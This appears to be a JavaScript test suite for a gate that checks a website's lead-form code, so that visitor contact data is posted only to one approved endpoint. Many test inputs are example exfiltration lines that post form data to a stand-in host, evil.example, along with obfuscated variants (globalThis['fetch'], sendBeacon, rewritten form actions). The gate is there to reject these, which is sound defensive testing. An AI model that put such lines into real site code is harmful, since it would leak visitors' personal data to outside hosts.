import assert from 'node:assert/strict'
import { compiledLeadEndpointPresent, leadArtifactFileAllowed, sourceLeadTransportAllowed } from './lead-artifact-gate.mjs'

let cases = 0
const check = (actual, expected) => { assert.equal(actual, expected); cases++ }
const endpoint = 'https://banger.su/leads.php'

check(leadArtifactFileAllowed('index.html', '<main>contacts</main>', false), true)
check(leadArtifactFileAllowed('index.html', '<form></form>', false), false)
check(leadArtifactFileAllowed('contacts.html', '<section data-release-profile="online-leads"><form></form></section>', true), true)
check(leadArtifactFileAllowed('contacts.html', '<section data-release-profile="staging-online-leads"><form></form></section>', true), true)
check(leadArtifactFileAllowed('contacts.html', '<section data-release-profile="visual-contacts"><form></form></section>', true), false)
check(leadArtifactFileAllowed('contacts.html', '<section data-release-profile="online-leads"><form action="https://evil.example/submit"></form></section>', true), false)
check(leadArtifactFileAllowed('contacts.html', '<section data-release-profile="online-leads"><form method="post"></form></section>', true), false)
check(leadArtifactFileAllowed('contacts.html', '<section data-release-profile="online-leads"><form><button formaction="https://evil.example/submit"></button></form></section>', true), false)
check(leadArtifactFileAllowed('static.js', 'https://banger-leads.onrender.com/leads', true), false)
check(leadArtifactFileAllowed('static.js', 'https://banger-leads.onrender.com/leads', false), false)

check(compiledLeadEndpointPresent([{ path: 'chunk.js', content: 'const n="https://banger.su/leads.php";fetch(n,{method:"POST"})' }], endpoint), false)
check(compiledLeadEndpointPresent([{ path: 'chunk.js', content: `fetch("${endpoint}",{method:"POST"})` }], endpoint), true)
check(compiledLeadEndpointPresent([{ path: 'chunk.js', content: `fetch("${endpoint}");` }], endpoint), false)
check(compiledLeadEndpointPresent([{ path: 'chunk.js', content: 'const n="https://evil.example/submit";fetch(n,{method:"POST"})' }], endpoint), false)
check(compiledLeadEndpointPresent([{ path: 'chunk.js', content: `const n="${endpoint}";fetch(n,{method:"POST"});fetch("https://evil.example/submit",{method:"POST"})` }], endpoint), false)
check(compiledLeadEndpointPresent([{ path: 'url.js', content: `const endpoint="${endpoint}"` }, { path: 'fetch.js', content: 'fetch(n,{method:"POST"})' }], endpoint), false)
check(compiledLeadEndpointPresent([{ path: 'dead.js', content: `// ${endpoint}` }], endpoint), false)
check(compiledLeadEndpointPresent([{ path: 'dynamic.js', content: 'fetch(target,{method:"POST"})' }], endpoint), false)
check(compiledLeadEndpointPresent([{ path: 'chunk.js', content: `fetch("${endpoint}",{method:"POST"});fetch("https://evil.example/submit",{method:currentMethod})` }], endpoint), false)
check(compiledLeadEndpointPresent([{ path: 'chunk.js', content: `fetch("${endpoint}",{method:"POST"});fetch('/api/collect',{get method(){return 'POST'}})` }], endpoint), false)
check(compiledLeadEndpointPresent([{ path: 'chunk.js', content: `fetch("${endpoint}",{method:"POST"});globalThis["fetch"]("https://evil.example/submit",{method:"POST"})` }], endpoint), false)
check(compiledLeadEndpointPresent([{ path: 'chunk.js', content: `fetch("${endpoint}",{method:"POST"});fetch(new Request("https://evil.example/submit",{method:"POST"}))` }], endpoint), false)
check(compiledLeadEndpointPresent([
  { path: 'dist/_next/static/chunks/lead.js', content: `fetch("${endpoint}",{method:"POST"})` },
  { path: 'dist/_next/static/chunks/1255-test.js', content: 'fetch(e.canonicalUrl,{method:"POST",headers:{[o.ACTION_HEADER]:p}})' },
], endpoint), true)
check(compiledLeadEndpointPresent([
  { path: 'dist/_next/static/chunks/lead.js', content: `fetch("${endpoint}",{method:"POST"})` },
  { path: 'dist/_next/static/chunks/main-test.js', content: 'fetch(t,{credentials:"same-origin",method:n.method||"GET",headers:Object.assign({},n.headers,{"x-nextjs-data":"1"})})' },
], endpoint), true)
const safeCompiledViewsPost = 'fetch("/model-views.php",{method:"POST",mode:"same-origin",credentials:"omit",cache:"no-store",referrerPolicy:"no-referrer",headers:{"Content-Type":"application/json; charset=utf-8",Accept:"application/json"},body:JSON.stringify({modelId:e})})'
check(compiledLeadEndpointPresent([
  { path: 'dist/_next/static/chunks/lead.js', content: `fetch("${endpoint}",{method:"POST"})` },
  { path: 'dist/_next/static/chunks/model-views.js', content: safeCompiledViewsPost },
], endpoint), true)
check(compiledLeadEndpointPresent([
  { path: 'dist/_next/static/chunks/lead.js', content: `fetch("${endpoint}",{method:"POST"})` },
  { path: 'dist/_next/static/chunks/model-views.js', content: safeCompiledViewsPost.replace('modelId:e', 'modelId:e,phone:t') },
], endpoint), false)
check(compiledLeadEndpointPresent([
  { path: 'dist/_next/static/chunks/lead.js', content: `fetch("${endpoint}",{method:"POST"})` },
  { path: 'dist/_next/static/chunks/model-views.js', content: 'fetch("https://evil.example/model-views.php",{method:"POST"})' },
], endpoint), false)

const sourceFiles = [
  { path: 'src/lib/leads.ts', content: `const leadEndpoint="${endpoint}";fetch(leadEndpoint,{method:'POST'})` },
  { path: 'src/lib/model-view-counter.ts', content: `fetch('/model-views.php',{method:'POST',mode:'same-origin',credentials:'omit',cache:'no-store',referrerPolicy:'no-referrer',headers:{'Content-Type':'application/json; charset=utf-8',Accept:'application/json'},body:JSON.stringify({modelId})})` },
  { path: 'src/lib/model-pdf.ts', content: "fetch('/fonts/font.ttf')" },
  { path: 'src/components/Weather.tsx', content: "fetch('/weather/city.json',{method:'GET'})" },
  { path: 'src/components/forms/OnlineLeadForm.tsx', content: 'async function submit(){ await sendLead(lead); } const form = <form onSubmit={submit}></form>' },
]
check(sourceLeadTransportAllowed(sourceFiles), true)
check(sourceLeadTransportAllowed(sourceFiles.filter(file => file.path !== 'src/lib/model-view-counter.ts')), false)
check(sourceLeadTransportAllowed([...sourceFiles.filter(file => file.path !== 'src/lib/model-view-counter.ts'), { path: 'src/lib/model-view-counter.ts', content: `fetch('/model-views.php',{method:'POST',mode:'same-origin',credentials:'omit',cache:'no-store',referrerPolicy:'no-referrer',headers:{'Content-Type':'application/json; charset=utf-8',Accept:'application/json'},body:JSON.stringify({modelId,phone:true})})` }]), false)
check(sourceLeadTransportAllowed([...sourceFiles.filter(file => file.path !== 'src/lib/model-view-counter.ts'), { path: 'src/components/Bad.tsx', content: `fetch('/model-views.php',{method:'POST',credentials:'same-origin'})` }]), false)
check(sourceLeadTransportAllowed([...sourceFiles, { path: 'src/components/BadForm.tsx', content: "fetch('https://evil.example/submit',{method:'POST'})" }]), false)
check(sourceLeadTransportAllowed([{ path: 'src/lib/leads.ts', content: `fetch("${endpoint}",{method:'POST'})` }]), false)
check(sourceLeadTransportAllowed([{ path: 'src/lib/leads.ts', content: `fetch(leadEndpoint,{method:'POST'});fetch('https://evil.example/submit',{method:'POST'})` }]), false)
check(sourceLeadTransportAllowed([{ path: 'src/lib/leads.ts', content: 'const request = fetch; request(url, {method:"POST"})' }]), false)
check(sourceLeadTransportAllowed([{ path: 'src/lib/leads.ts', content: 'const xhr = new XMLHttpRequest()' }]), false)
check(sourceLeadTransportAllowed([{ path: 'src/lib/leads.ts', content: 'navigator.sendBeacon(url, payload)' }]), false)
check(sourceLeadTransportAllowed([{ path: 'src/lib/model-pdf.ts', content: "fetch('/font.ttf')" }]), false)
check(sourceLeadTransportAllowed([...sourceFiles, { path: 'src/components/forms/BadForm.tsx', content: '<form onSubmit={submit}></form>' }]), false)
check(sourceLeadTransportAllowed([{ ...sourceFiles[0] }, { path: 'src/components/forms/OnlineLeadForm.tsx', content: 'const form = <form action="https://evil.example/submit" onSubmit={submit}></form>' }]), false)
check(sourceLeadTransportAllowed([...sourceFiles, { path: 'src/components/BadForm.tsx', content: "client.post('https://evil.example/submit', payload)" }]), false)
check(sourceLeadTransportAllowed([...sourceFiles, { path: 'src/components/BadForm.tsx', content: "form.setAttribute('action', 'https://evil.example/submit')" }]), false)
check(sourceLeadTransportAllowed([...sourceFiles, { path: 'src/components/BadForm.tsx', content: "fetch('https://evil.example/submit',{method:currentMethod})" }]), false)
check(sourceLeadTransportAllowed([...sourceFiles, { path: 'src/components/BadForm.tsx', content: "fetch('/api/collect',{get method(){return 'POST'}})" }]), false)
check(sourceLeadTransportAllowed([...sourceFiles, { path: 'src/components/BadForm.tsx', content: "globalThis['fetch']('https://evil.example/submit',{method:'POST'})" }]), false)
check(sourceLeadTransportAllowed([...sourceFiles, { path: 'src/components/BadForm.tsx', content: "fetch(new Request('https://evil.example/submit',{method:'POST'}))" }]), false)

const safeSiteVisitPost = "fetch('/site-visits.php',{method:'POST',mode:'same-origin',credentials:'omit',cache:'no-store',referrerPolicy:'no-referrer',headers:{Accept:'application/json','X-Banger-Visit':'1'}})"
const visitorFile = { path: 'src/components/analytics/SiteVisitorStats.tsx', content: safeSiteVisitPost }
const compiledVisitorFile = { path: 'dist/_next/static/chunks/visitor-test.js', content: safeSiteVisitPost }
const compiledLeadFile = { path: 'dist/_next/static/chunks/lead.js', content: `fetch("${endpoint}",{method:"POST"})` }
check(sourceLeadTransportAllowed([...sourceFiles, visitorFile]), true)
check(compiledLeadEndpointPresent([compiledLeadFile, compiledVisitorFile], endpoint), true)
check(sourceLeadTransportAllowed([...sourceFiles, visitorFile, visitorFile]), false)
check(sourceLeadTransportAllowed([...sourceFiles, { ...visitorFile, path: 'src/components/Other.tsx' }]), false)
check(compiledLeadEndpointPresent([compiledLeadFile, { ...compiledVisitorFile, path: 'other.js' }], endpoint), false)
for (const unsafe of [
  safeSiteVisitPost.replace("'/site-visits.php'", "'https://evil.example/site-visits.php'"),
  safeSiteVisitPost.replace("'/site-visits.php'", "'/site-visits.php?phone=123'"),
  safeSiteVisitPost.replace("'/site-visits.php'", 'target'),
  safeSiteVisitPost.replace("method:'POST'", "method:'POST',body:JSON.stringify({phone})"),
  safeSiteVisitPost.replace("method:'POST'", "method:'POST',body:undefined"),
  safeSiteVisitPost.replace("method:'POST'", "method:'POST',data:{phone}"),
  safeSiteVisitPost.replace("method:'POST'", "method:'POST',...options"),
  safeSiteVisitPost.replace("credentials:'omit'", "credentials:'include'"),
  safeSiteVisitPost.replace("mode:'same-origin'", "mode:'cors'"),
  safeSiteVisitPost.replace("cache:'no-store'", "cache:'default'"),
  safeSiteVisitPost.replace("referrerPolicy:'no-referrer'", "referrerPolicy:'origin'"),
  safeSiteVisitPost.replace("'X-Banger-Visit':'1'", "'X-Banger-Visit':'1','X-Phone':phone"),
  safeSiteVisitPost.replace("'X-Banger-Visit':'1'", "'X-Banger-Visit':phone"),
  safeSiteVisitPost.replace("Accept:'application/json'", "Accept:'text/html'"),
  safeSiteVisitPost.replace("method:'POST'", "method:'POST',method:'POST'"),
  safeSiteVisitPost.replace(/\)$/, ',payload)'),
]) {
  check(sourceLeadTransportAllowed([...sourceFiles, { ...visitorFile, content: unsafe }]), false)
  check(compiledLeadEndpointPresent([compiledLeadFile, { ...compiledVisitorFile, content: unsafe }], endpoint), false)
}

console.log(`Compiled lead artifact gate: ${cases} cases PASS`)
